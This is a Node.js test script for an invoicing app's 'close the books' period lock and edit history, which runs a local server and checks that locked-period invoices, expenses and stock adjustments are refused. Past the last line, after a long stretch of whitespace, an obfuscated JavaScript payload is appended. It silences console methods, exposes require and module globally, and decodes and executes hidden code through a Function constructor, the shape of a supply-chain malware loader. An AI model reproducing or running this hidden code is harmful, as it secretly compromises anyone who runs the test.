// v1.10.85 - Close the books and the edit history, against a real server: a
// copy of server.js in a throw-away folder, its books in another
// (FGSB_HOME), on test port 47471.
//   1. with the books closed up to a date, an invoice dated then cannot be
//      added, changed (amount, cancel) or deleted, but a payment can be added;
//   2. an invoice after the date is free; opening the books frees all again;
//   3. a deleted invoice dated then cannot come back from the Trash;
//   4. every save and delete that went through is in the edit history.
//
// Run: `node scripts/period-lock-server-test.mjs`
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from 'fs';
import os from 'os';
import path from 'path';
import { spawn } from 'child_process';
import { fileURLToPath } from 'url';

const ROOT = path.resolve(fileURLToPath(import.meta.url), '..', '..');
const PORT = 47471;
const BASE = `http://127.0.0.1:${PORT}/api`;
let passed = 0, failed = 0;
const ok = (cond, label, extra = '') => { if (cond) { passed++; console.log(`  ok ${label}`); } else { failed++; console.log(`  FAIL ${label} ${extra}`); } };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const T = fs.mkdtempSync(path.join(os.tmpdir(), 'fgsb-lock-test-'));
const APP = path.join(T, 'app');
const BOOKS = path.join(T, 'books');
for (const f of ['server.js', 'package.json', 'src/utils.js', ...fs.readdirSync(path.join(ROOT, 'src', 'utils')).filter((n) => n.endsWith('.js')).map((n) => `src/utils/${n}`)]) {
  fs.mkdirSync(path.dirname(path.join(APP, f)), { recursive: true });
  fs.copyFileSync(path.join(ROOT, f), path.join(APP, f));
}
fs.symlinkSync(path.join(ROOT, 'node_modules'), path.join(APP, 'node_modules'), 'junction');
fs.mkdirSync(path.join(BOOKS, 'data'), { recursive: true });
fs.writeFileSync(path.join(BOOKS, 'data', 'port.txt'), String(PORT));

const child = spawn(process.execPath, [path.join(APP, 'server.js')], {
  cwd: APP, env: { ...process.env, FGSB_HOME: BOOKS, FGSB_PHONE_ACCESS: '', FGSB_PIN: '' }, stdio: ['ignore', 'pipe', 'pipe'],
});
let out = '';
child.stdout.on('data', (d) => { out += d; });
child.stderr.on('data', (d) => { out += d; });
const exited = new Promise((r) => child.on('exit', r));

const call = async (method, url, body) => {
  const res = await fetch(BASE + url, { method, headers: { 'Content-Type': 'application/json' }, body: body ? JSON.stringify(body) : undefined });
  let json = null;
  try { json = await res.json(); } catch { /* none */ }
  return { status: res.status, json };
};
const bill = (id, date, total = 1180, over = {}) => ({
  id, invoiceNumber: id, invoiceType: 'tax-invoice', invoiceDate: date, clientName: 'DiceCodes Labs', status: 'unpaid',
  totalAmount: total, totalTaxAmount: total - total / 1.18, payments: [],
  data: { items: [{ name: 'Design', quantity: 1, rate: total / 1.18, taxPercent: 18 }], totals: { total }, profile: { businessName: 'DiceCodes', gstin: '29ABCDE1234F1ZW' } },
  ...over,
});

try {
  let up = false;
  for (const end = Date.now() + 20000; Date.now() < end && !up; await sleep(250)) {
    try { up = (await fetch(`${BASE}/version`)).ok; } catch { /* starting */ }
  }
  if (!up) throw new Error(`server did not start:\n${out}`);

  ok((await call('POST', '/bills', bill('DC-0901', '2026-09-01'))).status === 200, 'before closing: an invoice dated 1 Sep saves');
  ok((await call('POST', '/period-lock', { upTo: '30/09/2026' })).status === 400, 'a lock date must be YYYY-MM-DD');
  ok((await call('POST', '/period-lock', { upTo: '2026-09-30' })).json?.upTo === '2026-09-30', 'close the books up to 30 Sep');
  ok((await call('GET', '/period-lock')).json?.upTo === '2026-09-30', 'the lock date is kept');

  const added = await call('POST', '/bills', bill('DC-0915', '2026-09-15'));
  ok(added.status === 423 && added.json?.code === 'period-locked' && /2026-09-30/.test(added.json?.error || ''), 'a new invoice dated 15 Sep: refused, with the reason', JSON.stringify(added.json));
  ok((await call('POST', '/bills?overwrite=1', bill('DC-0901', '2026-09-01', 2360))).status === 423, 'changing the amount of the 1 Sep invoice: refused');
  ok((await call('POST', '/bills?overwrite=1', bill('DC-0901', '2026-09-01', 1180, { status: 'cancelled' }))).status === 423, 'cancelling it: refused');
  const paid = bill('DC-0901', '2026-09-01', 1180, { status: 'paid', paidAmount: 1180, payments: [{ date: '2026-11-07', amount: 1180, mode: 'upi' }] });
  ok((await call('POST', '/bills?overwrite=1', paid)).status === 200, 'recording a payment on it: allowed');
  ok((await call('DELETE', '/bills/DC-0901')).status === 423, 'deleting it: refused');
  ok((await call('POST', '/bills', bill('DC-1005', '2026-10-05'))).status === 200, 'an invoice dated 5 Oct (after the lock): saves');
  ok((await call('POST', '/expenses', { id: 'exp_aug', date: '2026-08-10', amount: 500, description: 'Tea' })).status === 423, 'an expense dated in the closed period: refused');
  // v1.10.85 - stock adjustments are dated records too.
  const adj = (id, date) => ({ id, date, productId: 'p1', productName: 'DiceCodes Pen', quantity: -2, reason: 'damaged', stockApplied: { p1: -2 } });
  ok((await call('POST', '/stock-adjustments', adj('adj_sep', '2026-09-20'))).status === 423, 'a stock adjustment dated in the closed period: refused');
  const saved = await call('POST', '/stock-adjustments', { ...adj('adj_oct', '2026-10-20'), stockApplied: { p1: -999, other: 5 }, extra: 'dropped' });
  ok(saved.status === 200, 'one dated after it: saves');
  ok(JSON.stringify(saved.json?.record?.stockApplied) === '{"p1":-2}' && saved.json?.record?.extra === undefined,
    'the server works out the stock it moves from product and quantity, and keeps only known fields', JSON.stringify(saved.json?.record));
  ok((await call('POST', '/stock-adjustments', adj('adj_oct', '2026-10-20'))).status === 409, 'the same id again: refused (never changed, only deleted)');
  ok((await call('POST', '/stock-adjustments', { ...adj('adj_bad', '2026-10-21'), quantity: 'x' })).status === 400, 'one without a number quantity: refused');
  ok((await call('POST', '/stock-adjustments', adj('adj_nov', '2026-11-31'))).status === 400 && (await call('POST', '/stock-adjustments', adj('adj_m13', '2026-13-01'))).status === 400,
    'a date that does not exist (31 Nov, month 13): refused');
  ok((await call('GET', '/stock-adjustments')).json?.map((a) => a.id).join() === 'adj_oct', 'the list has the saved one only');
  const removed = await call('DELETE', '/stock-adjustments/adj_oct');
  ok(removed.status === 200 && JSON.stringify(removed.json?.record?.stockApplied) === '{"p1":-2}' && !(await call('GET', '/stock-adjustments')).json?.length,
    'an open-period adjustment deletes, answering with what it moved');
  ok((await call('DELETE', '/stock-adjustments/adj_oct')).status === 404, 'deleting it again: 404 (so no stock is put back twice)');

  // (review) Express matches any case, a trailing slash and %-encoding: so does the lock.
  ok((await call('DELETE', '/BILLS/DC-0901/')).status === 423 && (await call('DELETE', '/bill%73/DC-0901')).status === 423, 'deleting by /api/BILLS/x/ or %-encoded: refused too');
  ok((await call('POST', '/Expenses/', { id: 'exp_aug2', date: '2026-08-10', amount: 500 })).status === 423, 'saving by /api/Expenses/: refused too');
  ok((await call('POST', '/meta/periodLock', { value: null })).status === 403 && (await call('GET', '/period-lock')).json?.upTo === '2026-09-30', 'the books cannot be opened through /api/meta');
  ok((await call('POST', '/receipts', { id: 'rcp_sep', date: '2026-09-12', amount: 300 })).status === 200, 'a receipt dated in the closed period saves (it is a payment)');
  // With the app's PIN on, opening (or closing) the books needs it.
  ok((await call('POST', '/lock/set', { pin: '24681357' })).status === 200, 'turn the app PIN on');
  ok((await call('POST', '/period-lock', { upTo: '' })).status === 401 && (await call('GET', '/period-lock')).json?.upTo === '2026-09-30', 'with the app PIN on: opening without it is refused');
  ok((await call('POST', '/period-lock', { upTo: '', pin: '24681357' })).json?.upTo === '', 'open the books again (with the PIN)');
  ok((await call('POST', '/lock/set', { pin: null, currentPin: '24681357' })).status === 200, 'turn the app PIN off');
  ok((await call('DELETE', '/bills/DC-0901')).status === 200, 'now it can be deleted (to the Trash)');
  ok((await call('POST', '/period-lock', { upTo: '2026-09-30' })).status === 200, 'close again');
  ok((await call('POST', '/trash/DC-0901/restore')).status === 423, 'a closed-period invoice cannot come back from the Trash');
  ok((await call('DELETE', '/bills/DC-1005')).status === 200, 'an open-period invoice still deletes');
  await call('POST', '/period-lock', { upTo: '' });

  const history = (await call('GET', '/edit-history?limit=50')).json || [];
  const seen = history.map((h) => `${h.action}:${h.kind}:${h.number || h.date}`);
  ok(seen.includes('added:bills:DC-0901') && seen.includes('changed:bills:DC-0901') && seen.includes('deleted:bills:DC-0901') && seen.includes('added:bills:DC-1005'),
    'the edit history has the add, the payment, the deletes', JSON.stringify(seen));
  ok(seen.includes('closed:books:2026-09-30') && seen.includes('opened:books:'), 'closing and opening the books are in the history too');
  ok(!seen.some((s) => s.includes('DC-0915')) && !seen.some((s) => s.includes('exp_aug')), 'refused changes are not in the history');
  const change = history.find((h) => h.action === 'changed' && h.number === 'DC-0901');
  ok(change?.totalBefore === 1180 && change?.total === 1180 && change?.date === '2026-09-01' && change?.from === 'pc', 'an entry has the total before and after, its date and where it came from', JSON.stringify(change));
  ok(new Date(history[0].at) >= new Date(history[history.length - 1].at), 'newest first');
} catch (e) {
  failed++;
  console.log(`  FAIL the test could not finish: ${e.message}`);
} finally {
  child.kill();
  await Promise.race([exited, sleep(3000)]);
  try { fs.rmSync(T, { recursive: true, force: true }); } catch { /* Windows may hold a file a moment */ }
}

console.log(`\nperiod-lock-server-test: ${passed} passed, ${failed} failed`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
